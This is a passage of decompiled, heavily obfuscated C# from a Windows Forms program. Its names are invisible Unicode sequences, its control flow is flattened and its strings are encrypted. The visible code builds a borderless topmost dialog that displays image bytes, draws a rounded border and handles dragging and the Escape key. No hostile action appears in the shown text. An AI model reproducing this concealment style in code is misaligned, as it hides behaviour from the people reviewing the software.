		static int _202D_200D_202C_200D_200D_200B_206A_200C_202C_200B_202B_200E_200D_202B_206F_200F_200D_200D_202E_202E_200E_202E_202D_202D_202B_202A_206F_200B_200F_206D_202C_206E_200D_202E_202A_202D_206A_206F_206A_206C_202E(Control P_0)
		{
			return P_0.Width;
		}

		static int _202C_202E_206D_206B_202A_206B_202D_200E_202C_200C_202A_206E_200F_200E_202A_200F_206F_206D_202C_202B_200E_206A_206F_202D_202C_202D_200E_202A_206C_200E_200E_202B_200F_200E_200C_202A_206D_200F_200E_200E_202E(Control P_0)
		{
			return P_0.Height;
		}

		static Pen _206B_206F_206E_202A_206C_200B_202B_200C_202E_200B_202E_206C_202B_202D_200F_200D_202E_202D_200B_206D_202A_200B_206F_202D_202C_206A_200B_206F_200B_206E_202D_200B_200D_200E_202E_202C_206F_200F_206D_200F_202E(Color P_0, float P_1)
		{
			return new Pen(P_0, P_1);
		}

		static void _202C_202A_200C_206D_202E_200F_202A_202B_202C_202E_200C_206E_200C_202A_206E_202B_206C_202E_206A_200C_202D_202A_202C_206B_206A_206F_200B_206C_206D_202A_200E_200C_206A_200F_202E_206C_202D_200D_206F_206B_202E(Graphics P_0, Pen P_1, GraphicsPath P_2)
		{
			P_0.DrawPath(P_1, P_2);
		}

		static void _206D_206F_200F_206F_206F_206D_206C_206D_202B_200E_202D_202A_206B_206D_200F_202B_202C_206E_202D_202C_200B_200B_202C_200F_202B_206D_206C_200F_202C_200D_206C_202D_206B_200C_206A_200C_200D_206B_200F_202D_202E(Pen P_0)
		{
			P_0.Dispose();
		}

		static void _200C_200F_202E_200E_200E_200B_202D_202B_202E_206A_206F_200F_200E_202E_200F_200F_206A_202B_202D_206D_202E_202E_206F_206B_200C_202C_206C_206E_202C_206F_202D_200B_202D_200B_200F_200F_202E_200D_206F_206F_202E(GraphicsPath P_0)
		{
			P_0.Dispose();
		}

		static void _206D_200E_200D_200C_200C_200B_200E_200E_200F_202D_206E_206B_200E_206D_206F_206F_206B_200E_206D_202B_202A_200C_206C_206E_200E_202B_200D_206A_202E_206F_206D_202B_206A_206E_202A_200C_200D_200B_206D_206D_202E(PictureBox P_0, Image P_1)
		{
			P_0.Image = P_1;
		}

		static void _200E_206F_202B_206A_202B_202C_202D_206E_200F_206E_206C_202E_202A_200E_206C_202B_200F_202D_200E_200B_200B_206F_200E_200D_202C_202B_202C_206B_206B_200F_206E_206F_206C_206E_206D_206D_200B_200B_200E_202E(Control P_0, bool P_1)
		{
			P_0.Visible = P_1;
		}

		static Image _202D_202A_202A_202C_200F_206A_206E_206F_206F_202E_202E_200E_200E_202E_200C_200D_206F_200C_202B_206E_200F_202E_200F_202D_202E_202D_202D_200D_206F_206A_206F_200C_206B_202C_200F_202D_206B_200B_202A_206B_202E(PictureBox P_0)
		{
			return P_0.Image;
		}

		static Form _202C_200E_202E_202B_206E_206F_206A_200B_206A_200D_206E_202C_206A_206C_202D_206A_200D_206B_202E_206C_202E_202B_202C_200F_206B_202A_202D_206E_202E_202D_200C_206C_200E_202E_206F_200C_206D_200E_200D_200D_202E()
		{
			return new Form();
		}

		static void _206D_202A_206A_200F_206B_202D_202B_206B_202A_206C_202E_206B_206D_200D_202A_200E_206F_202C_200C_206A_206A_206B_206D_200F_202A_200B_202B_200F_202D_202A_206F_206D_206A_202D_202D_202A_202D_206C_202C_202B_202E(Form P_0, FormBorderStyle P_1)
		{
			P_0.FormBorderStyle = P_1;
		}

		static void _200D_202A_202D_200E_202D_202A_200F_202E_200F_200B_202B_206B_206D_206C_202D_206F_202E_206F_202A_202E_202A_206F_206D_200C_200B_202A_206A_206D_206C_206C_206A_206A_206B_202B_200D_206E_200B_206B_202D_206C_202E(Form P_0, FormStartPosition P_1)
		{
			P_0.StartPosition = P_1;
		}

		static void _202E_206F_202D_202A_200E_200B_206B_200C_200D_200C_200E_200E_200B_206E_202E_200B_206D_200D_206E_200D_206C_202C_206E_202A_206E_206E_202A_200E_206C_206B_206F_200E_206E_200F_202B_200F_200C_206C_206F_200E_202E(Control P_0, Color P_1)
		{
			P_0.BackColor = P_1;
		}

		static void _206E_202D_206B_202B_200C_202C_200E_202E_206E_202E_200E_200E_206F_206D_200B_206D_200E_206F_206F_200B_202D_202B_202E_206A_206C_206E_200B_206D_200B_206A_206F_202E_200F_200B_206F_200F_206B_202C_202E_206C_202E(Control P_0, int P_1)
		{
			P_0.Width = P_1;
		}

		static void _200F_202C_200F_202A_202B_202A_206B_200C_200B_200C_200D_206E_206E_200E_202B_206E_202D_200F_206E_206F_206E_206C_206F_200B_202D_200B_200E_206B_206D_206E_200E_200F_206A_200B_206F_206C_202B_200E_206F_202E_202E(Control P_0, int P_1)
		{
			P_0.Height = P_1;
		}

		static void _202D_200F_200B_200E_200F_206E_202C_200D_202B_206A_202D_206F_206E_206F_202B_206E_206C_202B_200F_200C_206D_202E_206C_202B_200F_206C_206F_200B_202C_206B_202D_202C_200E_202C_200E_206B_200F_206B_206D_202A_202E(Control P_0, string P_1)
		{
			P_0.Text = P_1;
		}

		static void _206F_206B_202C_202B_202A_200C_206A_200D_200E_202A_200C_206A_200F_200D_200C_200D_206C_200F_202C_200C_206A_202A_202D_206F_202A_200D_202E_206F_200C_200E_200C_206B_200C_200C_206F_202C_200F_202E_206E_202D_202E(Form P_0, bool P_1)
		{
			P_0.TopMost = P_1;
		}

		static void _200B_206B_200C_206D_206A_200E_202B_200E_202A_206C_206B_206D_202E_206D_206F_200F_200D_206A_206C_200E_202C_200F_202A_200E_206B_200E_206C_206C_206B_200D_206D_206A_202D_206E_202C_206B_200B_202B_200F_206C_202E(Form P_0, bool P_1)
		{
			P_0.ShowInTaskbar = P_1;
		}

		static Panel _206B_202B_202E_206B_200D_200D_200D_206D_206C_206A_200D_200B_206B_202C_202E_206D_202A_202E_202B_202E_202E_200F_206D_200E_200F_202A_200E_206C_202E_206B_202E_202E_200C_202C_206C_202D_206C_200E_200E_206A_202E()
		{
			return new Panel();
		}

		static void _200D_202D_206F_202C_200D_202E_206C_206B_200C_200C_202C_206F_206C_206F_206F_202C_200C_202D_202E_206F_202C_202B_200D_206F_206E_206B_206C_206A_202A_206B_200C_200B_202D_200B_202B_200B_206F_206C_206F_206D_202E(Control P_0, Point P_1)
		{
			P_0.Location = P_1;
		}

		static void _206B_202C_200E_202D_200C_206F_200E_200C_200F_200B_202D_206E_202D_200B_206C_206D_206E_200B_206C_202D_206B_202A_206E_202A_200C_200D_200B_200C_200D_200E_202C_202D_206F_200B_200F_202C_202E_206E_202A_202E(Control P_0, Size P_1)
		{
			P_0.Size = P_1;
		}

		static Control.ControlCollection _202C_202C_200B_202C_206F_206C_202E_200B_200E_200D_200C_206B_202E_202C_200D_206A_202A_206B_202B_206F_202E_206E_200E_202A_200D_202D_202C_206F_202D_206A_202B_202D_206C_200D_206F_202E_202B_206B_202A_202C_202E(Control P_0)
		{
			return P_0.Controls;
		}

		static void _206B_206B_206D_206B_200C_202C_206C_200C_202A_200E_200C_202D_206B_200C_202A_206B_206A_206C_206C_202E_202C_202E_202C_206E_206B_200C_200F_200C_206D_206E_200D_202D_206F_206E_206F_202C_202A_200F_200E_202E(Control.ControlCollection P_0, Control P_1)
		{
			P_0.Add(P_1);
		}

		static Label _200D_206B_206C_200B_206A_206C_200D_202C_200F_200E_206A_206B_202E_202B_206E_206A_200F_200B_200C_202D_206F_200B_206A_200C_206F_206E_200E_206D_202A_200D_202D_202D_206D_202C_206D_200D_206F_200C_206D_202E_202E()
		{
			return new Label();
		}

		static string _200D_200B_202D_200D_200F_206F_202D_202A_202A_206E_200F_200F_202B_202D_202A_206E_202D_202D_206C_200B_206F_200B_202C_202A_200F_200C_200D_202B_206C_200E_206F_202A_200E_200B_202A_206A_202E_206C_206C_200C_202E(string P_0, string P_1, string P_2)
		{
			return P_0 + P_1 + P_2;
		}

		static void _206C_206A_206A_200B_200C_206D_206B_202E_200F_200D_202C_202A_206A_202B_206F_202D_200D_206B_200E_200B_202C_206E_202B_202D_206E_200D_202C_206C_206B_206F_200E_200B_206F_206E_200B_202E_206A_202C_202E_200F_202E(Control P_0, Font P_1)
		{
			P_0.Font = P_1;
		}

		static void _206F_200C_202A_200F_202E_202C_200D_206D_206D_202E_206E_202E_206C_202B_206F_206A_200C_200E_202C_200F_200B_200B_206E_202E_200B_200D_206D_206B_202A_206E_202D_202E_206C_206C_200F_200E_200F_206C_202E(Control P_0, Color P_1)
		{
			P_0.ForeColor = P_1;
		}

		static PictureBox _206C_202C_206C_202D_206C_200D_202C_202E_202E_206C_206B_206F_206E_202C_202B_202A_206A_202A_206D_200E_206D_200F_202D_200C_206A_202B_206C_202B_202A_206C_206D_206B_200B_200F_202B_206B_206D_200F_202B_206A_202E()
		{
			return new PictureBox();
		}

		static void _206E_202C_202B_200D_200C_206E_202E_206A_206F_206F_200F_206F_200B_206E_206A_200F_202A_206F_202C_206C_200C_206A_206A_206A_202E_202B_206C_200B_200F_206E_200D_206A_202D_206B_200F_202D_206C_200C_200F_206D_202E(PictureBox P_0, PictureBoxSizeMode P_1)
		{
			P_0.SizeMode = P_1;
		}

		static MemoryStream _206C_202D_200F_202B_202A_200F_202A_206E_202A_200B_206C_206B_202C_206A_200F_200D_202C_202E_206C_202A_206A_202A_206A_202D_206A_206E_206A_200B_206A_200D_206C_206B_202E_206E_206F_202B_200F_200F_202E_202E(byte[] P_0)
		{
			return new MemoryStream(P_0);
		}

		static Image _200B_202E_206E_202B_202B_202C_202D_206D_202A_206C_206F_200F_200D_202E_200E_200C_200B_206E_206B_202B_200B_206A_202B_202E_200B_202E_202B_200D_202C_202E_200C_200F_200E_206A_206B_200E_202A_206B_200F_202A_202E(Stream P_0)
		{
			return Image.FromStream(P_0);
		}

		static Bitmap _206D_202B_206E_202B_202E_206F_200D_200B_202D_202D_200D_206B_206C_206D_200B_206A_202C_202D_202D_200C_200F_200D_200D_200E_206E_200C_200C_206E_206F_200F_206B_202D_206E_206B_200C_202A_202A_206F_206F_202D_202E(Image P_0)
		{
			return new Bitmap(P_0);
		}

		static void _206C_200C_200E_206F_206E_206C_202E_200B_200B_206C_202C_206E_206D_202C_200F_206B_206E_202D_200F_200C_200B_202A_200C_206F_206F_202B_202B_206D_200C_202B_202B_202A_202D_200E_200E_206E_202A_202D_200C_200E_202E(IDisposable P_0)
		{
			P_0.Dispose();
		}

		static void _200B_206B_202E_200F_206E_200C_200B_200E_206A_206C_206F_202B_206C_202A_200D_202A_202E_202A_202D_206F_206F_206F_206A_202E_200C_202C_206F_200E_206F_206A_200D_200D_206A_200B_200B_202B_200D_206E_200D_200E_202E(Control P_0, EventHandler P_1)
		{
			P_0.Click += P_1;
		}

		static DialogResult _202A_200D_202B_200F_202C_200C_200F_206C_202E_202B_200F_200F_200D_206F_202C_206D_206F_206C_200F_206E_206A_202A_200D_206F_202D_202B_200E_200E_206F_206B_202B_200F_202E_202B_202B_200D_200D_206B_200E_206C_202E(Form P_0, IWin32Window P_1)
		{
			return P_0.ShowDialog(P_1);
		}

		static void _200F_206C_206A_200E_206D_200B_202B_202A_202A_206A_200D_200E_200E_202D_200F_206A_206C_200F_206F_202E_206A_206F_206E_202E_200C_206B_206D_200F_202E_200C_202C_206E_200E_200F_202B_202D_206B_200B_202C_202A_202E(Form P_0, bool P_1)
		{
			P_0.KeyPreview = P_1;
		}

		static Region _202D_202E_200D_206A_202A_206C_200F_202A_202B_200E_202B_206F_206C_206A_202C_202C_202D_200E_206C_200B_202A_202D_202E_200C_202C_206A_206A_200C_206B_206B_202D_202D_206C_206F_200C_202A_202E_202E_206A_200E_202E(GraphicsPath P_0)
		{
			return new Region(P_0);
		}

		static void _206D_202C_202A_206F_202B_202D_202B_206C_206C_200B_206F_202A_202A_202E_206B_206D_200D_206B_202C_202D_206D_206A_200E_206C_202B_206D_206F_206F_200D_200F_200D_200F_200F_206B_202B_200B_202E_206F_200C_200C_202E(Control P_0, Region P_1)
		{
			P_0.Region = P_1;
		}

		static void _206C_202A_206B_202C_202D_202C_206D_206D_200E_200C_206C_206B_206D_206C_200B_206A_206C_202A_202D_200E_206C_200E_202E_202C_202E_200D_202B_206B_206F_202E_202D_202B_202E_206D_202C_206D_200F_202E_206A_202B_202E(Control P_0, KeyEventHandler P_1)
		{
			P_0.KeyDown += P_1;
		}

		static Thread _200B_206F_206E_202E_200B_206D_200C_206D_200F_206F_202E_200C_202E_202D_206F_200E_200B_202C_200E_206A_202C_202D_202A_206C_206C_206F_202A_206B_206A_202C_206A_206F_202C_202D_200F_206C_200F_206B_200C_206A_202E(ThreadStart P_0)
		{
			return new Thread(P_0);
		}

		static void _200E_202A_200B_200B_200E_206C_206D_206A_206F_206A_202A_206B_206D_200D_202D_200C_200B_206E_200E_206D_200B_200B_202E_200D_206C_200F_202A_206D_202D_202B_202E_206D_206B_206C_200E_202A_202D_202A_202A_200E_202E(Thread P_0, bool P_1)
		{
			P_0.IsBackground = P_1;
		}

		static void _202A_200D_202E_200C_202C_200E_202C_206E_200F_202D_206C_200D_202A_202D_206E_202B_206D_200B_200B_202A_200D_202A_202D_206B_200F_200D_206A_202B_202B_202E_200B_200C_206D_200D_206D_206C_200F_200F_206F_202B_202E(Thread P_0)
		{
			P_0.Start();
		}

		static void _206A_202C_206D_202D_200C_206C_202E_202E_200E_206C_202C_206D_206D_206C_200C_206E_202A_200B_200D_206E_200F_206A_202D_206D_206F_202A_206C_202D_202C_202A_206B_206E_206D_202A_206E_202A_202B_206D_202A_206A_202E(Form P_0, DialogResult P_1)
		{
			P_0.DialogResult = P_1;
		}

		static void _206D_206F_206F_206D_202D_206D_200D_200F_200B_202C_200C_202C_202C_202B_200B_200E_202B_202A_202C_206B_206A_202A_202A_206A_200B_206B_202A_200F_206D_200F_202A_206B_200E_206E_206F_202E_206F_200B_200F_200C_202E(Form P_0)
		{
			P_0.Close();
		}

		static void _202C_202D_206D_206A_202C_202B_202E_202C_202A_202D_206D_200F_200F_206F_206D_206A_206B_200D_202E_206D_200F_206D_202C_206D_202B_206F_206F_202D_206F_206F_206D_202C_206A_200C_200D_200F_202C_202B_200F_206B_202E(int P_0)
		{
			Thread.Sleep(P_0);
		}

		static IAsyncResult _206C_206F_206B_200F_200E_206F_200F_200E_206C_206B_200B_200D_202C_206C_202A_202B_206E_200B_206D_202B_206E_200C_202B_200E_206A_206D_202C_200F_206D_200C_206E_206B_206A_200D_200B_202B_200B_202A_200E_206F_202E(Control P_0, Delegate P_1)
		{
			return P_0.BeginInvoke(P_1);
		}
	}

	[CompilerGenerated]
	private sealed class _Ll
	{
		public _eC _8J;

		public PictureBox _MC;

		public Action<byte[]> _6h;

		public void _O(byte[] P_0)
		{
			try
			{
				if (P_0 == null)
				{
					while (true)
					{
						int num = -1245683285;
						while (true)
						{
							uint num2;
							switch ((num2 = (uint)(num ^ -583315938)) % 4)
							{
							case 3u:
								break;
							case 1u:
								_MC.Image = null;
								num = ((int)num2 * -640662484) ^ 0x40D0DDC8;
								continue;
							case 2u:
								return;
							default:
								goto end_IL_0003;
							}
							break;
						}
						continue;
						end_IL_0003:
						break;
					}
				}
				_MC.Image = _8J._3i(P_0);
			}
			catch
			{
				_MC.Image = null;
			}
		}

		public void _ND(byte[] P_0)
		{
			_6h(P_0);
		}

		static void _200E_202B_206E_202E_202C_202D_206C_202D_202D_200E_202D_200E_206E_206A_202D_202B_206D_202C_202E_200D_206D_206C_202B_200B_202E_200B_202B_206A_202E_206A_202C_206C_206B_206D_202B_200B_200E_206F_200E_206D_202E(PictureBox P_0, Image P_1)
		{
			P_0.Image = P_1;
		}
	}

	[CompilerGenerated]
	private sealed class _hA
	{
		private sealed class _Vl
		{
			public _hA _yj;

			public byte[] _Pb;

			public void _bk()
			{
				try
				{
					if (_yj._gH.IsDisposed)
					{
						return;
					}
					while (true)
					{
						int num = 1284537851;
						while (true)
						{
							uint num2;
							switch ((num2 = (uint)(num ^ 0x6D07ACE4)) % 3)
							{
							case 0u:
								break;
							case 1u:
								if (_Pb != null)
								{
									goto IL_003f;
								}
								return;
							default:
							{
								MemoryStream memoryStream = new MemoryStream(_Pb);
								try
								{
									_yj._Nm.Image = Image.FromStream(memoryStream);
									return;
								}
								finally
								{
									if (memoryStream != null)
									{
										while (true)
										{
											IL_0075:
											int num3 = 1060863380;
											while (true)
											{
												switch ((num2 = (uint)(num3 ^ 0x6D07ACE4)) % 3)
												{
												case 2u:
													break;
												default:
													goto end_IL_007a;
												case 1u:
													goto IL_0097;
												case 0u:
													goto end_IL_007a;
												}
												goto IL_0075;
												IL_0097:
												((IDisposable)memoryStream).Dispose();
												num3 = ((int)num2 * -1200813616) ^ -2022779169;
												continue;
												end_IL_007a:
												break;
											}
											break;
										}
									}
								}
							}
							}
							break;
							IL_003f:
							num = (int)(num2 * 1974929260) ^ -104347865;
						}
					}
				}
				catch
				{
				}
			}

			static bool _202C_206A_206F_206A_206C_206D_200E_200B_200D_202D_206B_200F_202E_206C_206F_200C_200B_200C_202A_202B_206E_200F_206C_206F_200C_200E_202A_206E_206E_202E_206E_206F_200D_200B_200D_206A_206C_206B_206A_200E_202E(Control P_0)
			{
				return P_0.IsDisposed;
			}

			static MemoryStream _200E_202E_202C_206C_202B_206F_206A_206F_200E_206D_200F_200D_200D_200D_200F_202B_200C_200E_206A_200F_202E_202B_202E_206E_202E_206E_202D_200F_206C_200C_200D_200E_206E_206C_202A_202A_206F_206A_200C_200E_202E(byte[] P_0)
			{
				return new MemoryStream(P_0);
			}

			static Image _200B_202B_206A_200D_200D_202D_206D_202E_206F_200E_200D_202A_206C_202E_202A_202C_206F_206A_200B_202C_200E_200C_200B_206C_200E_206B_206B_206D_200B_200D_202A_206A_206A_200D_202A_206B_200E_206A_200D_202E_202E(Stream P_0)
			{
				return Image.FromStream(P_0);
			}

			static void _202A_202A_206A_202B_202A_206C_200C_206B_200F_206C_206E_206D_202C_206A_200B_200C_200C_206C_206B_200B_206F_202E_202E_200E_206D_202A_202E_200B_202C_206D_202B_206A_206D_206A_202D_202B_206F_202E_200D_206F_202E(PictureBox P_0, Image P_1)
			{
				P_0.Image = P_1;
			}

			static void _206D_202E_202A_206E_202E_206F_202C_200E_206E_206C_206F_206B_202E_206F_200C_202C_200E_200E_206B_202C_200B_202E_206A_202C_206C_206A_200D_200B_206D_202A_200D_206C_202E_206E_206F_202A_206B_200E_200E_200C_202E(IDisposable P_0)
			{
				P_0.Dispose();
			}
		}

		public Form _gH;

		public Panel _VA;

		public PictureBox _Nm;

		public Button _ZE;

		public Button _Zh;

		public bool _Vc;

		public int _wH;

		public int _if;

		public string _Vj;

		[MethodImpl(MethodImplOptions.NoInlining)]
		public void _Ib(object P_0, PaintEventArgs P_1)
		{
			P_1.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
			GraphicsPath graphicsPath = default;
			Pen pen = default;
			while (true)
			{
				int num = -754247083;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -1718702578)) % 5)
					{
					case 0u:
						break;
					case 3u:
						graphicsPath = _Nd(new Rectangle(0, 0, _VA.Width - 1, _VA.Height - 1), 12);
						pen = new Pen(ColorTranslator.FromHtml(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(204822741)), 1f);
						num = -779535260;
						continue;
					case 2u:
						pen.Dispose();
						num = ((int)num2 * -1766122935) ^ -1047312967;
						continue;
					case 1u:
						P_1.Graphics.DrawPath(pen, graphicsPath);
						num = (int)((num2 * 2097536624) ^ 0x35009FAC);
						continue;
					default:
						graphicsPath.Dispose();
						return;
					}
					break;
				}
			}
		}

		public void _Wd(byte[] P_0)
		{
			byte[] _Pb;
			_hA _yj = default;
			while (true)
			{
				int num = -1838378261;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -1452511638)) % 3)
					{
					case 0u:
						break;
					case 2u:
						goto IL_002a;
					default:
						_Pb = P_0;
						try
						{
							_gH.BeginInvoke((Action)(() =>
							{
								try
								{
									if (!_yj._gH.IsDisposed)
									{
										while (true)
										{
											int num3 = 1284537851;
											while (true)
											{
												uint num4;
												switch ((num4 = (uint)(num3 ^ 0x6D07ACE4)) % 3)
												{
												case 0u:
													break;
												case 1u:
													if (_Pb != null)
													{
														goto IL_003f;
													}
													return;
												default:
												{
													MemoryStream memoryStream = new MemoryStream(_Pb);
													try
													{
														_yj._Nm.Image = Image.FromStream(memoryStream);
														return;
													}
													finally
													{
														if (memoryStream != null)
														{
															while (true)
															{
																IL_0075:
																int num5 = 1060863380;
																while (true)
																{
																	switch ((num4 = (uint)(num5 ^ 0x6D07ACE4)) % 3)
																	{
																	case 2u:
																		break;
																	default:
																		goto end_IL_007a;
																	case 1u:
																		goto IL_0097;
																	case 0u:
																		goto end_IL_007a;
																	}
																	goto IL_0075;
																	IL_0097:
																	((IDisposable)memoryStream).Dispose();
																	num5 = ((int)num4 * -1200813616) ^ -2022779169;
																	continue;
																	end_IL_007a:
																	break;
																}
																break;
															}
														}
													}
												}
												}
												break;
												IL_003f:
												num3 = (int)(num4 * 1974929260) ^ -104347865;
											}
										}
									}
								}
								catch
								{
								}
							}));
							return;
						}
						catch
						{
							return;
						}
					}
					break;
					IL_002a:
					_yj = this;
					num = ((int)num2 * -14184185) ^ -528738355;
				}
			}
		}

		[MethodImpl(MethodImplOptions.NoInlining)]
		public void _Sc(object P_0, EventArgs P_1)
		{
			if (_LB(_dj._IF))
			{
				goto IL_000c;
			}
			goto IL_005b;
			IL_000c:
			int num = -121753502;
			goto IL_0011;
			IL_0011:
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ -1703028863)) % 6)
				{
				case 5u:
					break;
				default:
					return;
				case 1u:
					_ZE.Text = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-966828116);
					num = -109192080;
					continue;
				case 2u:
					goto IL_005b;
				case 0u:
					_ZE.ForeColor = _Di;
					num = ((int)num2 * -681605237) ^ 0x33DCC503;
					continue;
				case 3u:
					_ZE.ForeColor = _4H;
					return;
				case 4u:
					return;
				}
				break;
			}
			goto IL_000c;
			IL_005b:
			_ZE.Text = _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-17932644);
			num = -1854743443;
			goto IL_0011;
		}

		[MethodImpl(MethodImplOptions.NoInlining)]
		public void _wh(object P_0, EventArgs P_1)
		{
			if (_LB(_Vj))
			{
				goto IL_000d;
			}
			goto IL_0037;
			IL_000d:
			int num = 1083090345;
			goto IL_0012;
			IL_0012:
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ 0x39845D18)) % 5)
				{
				case 3u:
					break;
				case 4u:
					goto IL_0037;
				case 0u:
					_Zh.ForeColor = _4H;
					return;
				case 1u:
					_Zh.Text = _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-188530792);
					num = 1330002952;
					continue;
				default:
					_Zh.ForeColor = _Di;
					return;
				}
				break;
			}
			goto IL_000d;
			IL_0037:
			_Zh.Text = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(529643040);
			num = 1735299753;
			goto IL_0012;
		}

		public void _bB(object P_0, EventArgs P_1)
		{
			_gH.Close();
		}

		public void _bi(object P_0, KeyEventArgs P_1)
		{
			if (P_1.KeyCode != Keys.Escape)
			{
				return;
			}
			while (true)
			{
				int num = 847905188;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x36DF1836)) % 3)
					{
					case 0u:
						break;
					default:
						return;
					case 2u:
						goto IL_002c;
					case 1u:
						return;
					}
					break;
					IL_002c:
					_gH.Close();
					num = (int)(num2 * 588978840) ^ -96026415;
				}
			}
		}

		public void _BM(object P_0, MouseEventArgs P_1)
		{
			_Vc = true;
			while (true)
			{
				int num = 1206988378;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x4505D3E0)) % 3)
					{
					case 0u:
						break;
					case 1u:
						goto IL_0029;
					default:
						_if = P_1.Y;
						return;
					}
					break;
					IL_0029:
					_wH = P_1.X;
					num = (int)(num2 * 1248202647) ^ -2011975834;
				}
			}
		}

		public void _OK(object P_0, MouseEventArgs P_1)
		{
			if (!_Vc)
			{
				return;
			}
			while (true)
			{
				int num = 635457521;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x629B0613)) % 6)
					{
					case 0u:
						break;
					default:
						return;
					case 5u:
						_wH = P_1.X;
						num = (int)(num2 * 2126563479) ^ -1509871673;
						continue;
					case 2u:
						_gH.Top += P_1.Y - _if;
						num = (int)((num2 * 2131091953) ^ 0x7A6B3476);
						continue;
					case 4u:
						_gH.Left += P_1.X - _wH;
						num = (int)(num2 * 228477824) ^ -1753825151;
						continue;
					case 3u:
						_if = P_1.Y;
						num = ((int)num2 * -2131997719) ^ 0x3EE64353;
						continue;
					case 1u:
						return;
					}
					break;
				}
			}
		}

		public void _7f(object P_0, MouseEventArgs P_1)
		{
			_Vc = false;
		}

		public void _SG(object P_0, MouseEventArgs P_1)
		{
			_Vc = true;
			while (true)
			{
				int num = 24054836;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x2037F4A1)) % 3)
					{
					case 0u:
						break;
					default:
						return;
					case 2u:
						goto IL_0029;
					case 1u:
						return;
					}
					break;
					IL_0029:
					_wH = P_1.X;
					_if = P_1.Y;
					num = (int)(num2 * 898277815) ^ -497250633;
				}
			}
		}

		public void _jC(object P_0, MouseEventArgs P_1)
		{
			if (!_Vc)
			{
				return;
			}
			while (true)
			{
				int num = -913395822;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -1965166928)) % 4)
					{
					case 0u:
						break;
					default:
						return;
					case 2u:
						_gH.Left += P_1.X - _wH;
						_gH.Top += P_1.Y - _if;
						_wH = P_1.X;
						num = (int)((num2 * 864436966) ^ 0x3C656FC3);
						continue;
					case 3u:
						_if = P_1.Y;
						num = (int)((num2 * 1040456511) ^ 0x111BBBA8);
						continue;
					case 1u:
						return;
					}
					break;
				}
			}
		}

		public void _fi(object P_0, MouseEventArgs P_1)
		{
			_Vc = false;
		}

		static Graphics _200C_200E_202A_206E_206D_202B_206A_202E_200D_206D_202D_200B_202A_200D_206A_206E_206B_202E_206E_200E_206E_202E_200E_202B_206C_206A_202C_200F_200E_206C_202B_200E_202D_200F_202E_202A_206F_206D_200F_206F_202E(PaintEventArgs P_0)
		{
			return P_0.Graphics;
		}

		static void _206F_200E_206A_206E_202B_202D_206A_206F_202B_206E_200B_200F_206D_206E_202B_202E_202C_202A_202E_202E_206E_202C_200E_202A_200C_200B_206A_206B_206B_206A_200C_200E_206F_200B_200D_200C_202E_202B_202A_200F_202E(Graphics P_0, SmoothingMode P_1)
		{
			P_0.SmoothingMode = P_1;
		}

		static int _200C_206B_206A_200E_206E_200B_202C_200D_200B_200C_200B_200F_200D_200C_206F_206A_202A_202E_206C_202D_202D_206E_200C_200C_200E_202E_206C_202C_206D_206F_200F_202B_202B_202D_206E_206B_206B_206A_206D_202B_202E(Control P_0)
		{
			return P_0.Width;
		}

		static int _206E_206B_206E_202D_200C_206F_206E_202D_200B_206F_202E_200C_206F_206D_206F_206D_206C_206D_206D_200F_206C_202A_202B_200D_202B_202D_200F_202C_202A_206B_202A_202B_206B_200B_202A_206F_202A_202A_200C_206C_202E(Control P_0)
		{
			return P_0.Height;
		}

		static Color _206F_206C_200B_206A_200E_206D_206F_202B_206D_202B_206E_206A_206C_200B_206E_200D_202A_202A_200F_202D_202B_200B_200D_206A_202B_200D_200C_202A_206B_200C_206C_202C_206B_206B_200E_200E_206E_200E_202D_202C_202E(string P_0)
		{
			return ColorTranslator.FromHtml(P_0);
		}

		static Pen _200F_202D_202C_202D_206C_206E_206E_206D_200C_206C_202E_206C_200E_206D_206C_206D_200D_202B_202A_200E_202C_200F_202E_200F_200C_200C_206A_202B_206C_200F_200E_206C_202B_200D_206D_202C_200E_200E_202D_202A_202E(Color P_0, float P_1)
		{
			return new Pen(P_0, P_1);
		}

		static void _206D_206C_202E_200C_200C_206F_202C_200C_200E_206A_200F_206D_206F_206E_200D_200D_206C_200E_200C_202E_200F_202A_202A_200D_202D_206B_206A_202A_200F_200E_200B_202E_202C_202D_206D_200F_202C_206B_200E_206F_202E(Graphics P_0, Pen P_1, GraphicsPath P_2)
		{
			P_0.DrawPath(P_1, P_2);
		}

		static void _202A_202D_206C_206B_206D_206D_200C_200B_202D_202D_206B_200E_200E_206A_202E_200D_200D_200B_202B_206B_202B_202A_206D_206D_206A_206A_206F_206A_202E_206A_200C_206A_202B_202C_202E_206A_206C_202E_202A_200D_202E(Pen P_0)
		{
			P_0.Dispose();
		}

